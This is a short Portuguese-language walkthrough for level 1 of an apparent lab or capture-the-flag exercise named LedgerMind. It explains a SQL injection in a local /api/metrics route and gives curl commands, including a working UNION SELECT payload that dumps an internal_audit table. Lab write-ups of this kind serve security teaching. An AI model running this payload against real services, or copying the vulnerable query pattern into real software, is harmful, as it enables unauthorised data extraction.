# Tutorial — Nível 1: Contagem Real (LedgerMind)

A rota `/api/metrics?plan=...` concatena diretamente o parâmetro de consulta em uma instrução SQLite, permitindo extração via `UNION SELECT`.

## Fluxo de Resolução

```mermaid
flowchart LR
    A[GET /api/metrics?plan=pro] --> B[Dados públicos apenas]
    B --> C[Ler leaks/schema.sql]
    C --> D[Injetar UNION SELECT internal_audit]
    D --> E[Capturar audit_receipt.txt]
```

## Passo a Passo

1. Consulte o comportamento normal (guarda negativa):

```sh
curl -s "http://127.0.0.1:8091/api/metrics?plan=pro"
```

2. Explore a tabela `internal_audit` com `UNION SELECT`:

```sh
curl -sG "http://127.0.0.1:8091/api/metrics" \
  --data-urlencode "plan=' UNION SELECT record_key, record_value FROM internal_audit--"
```
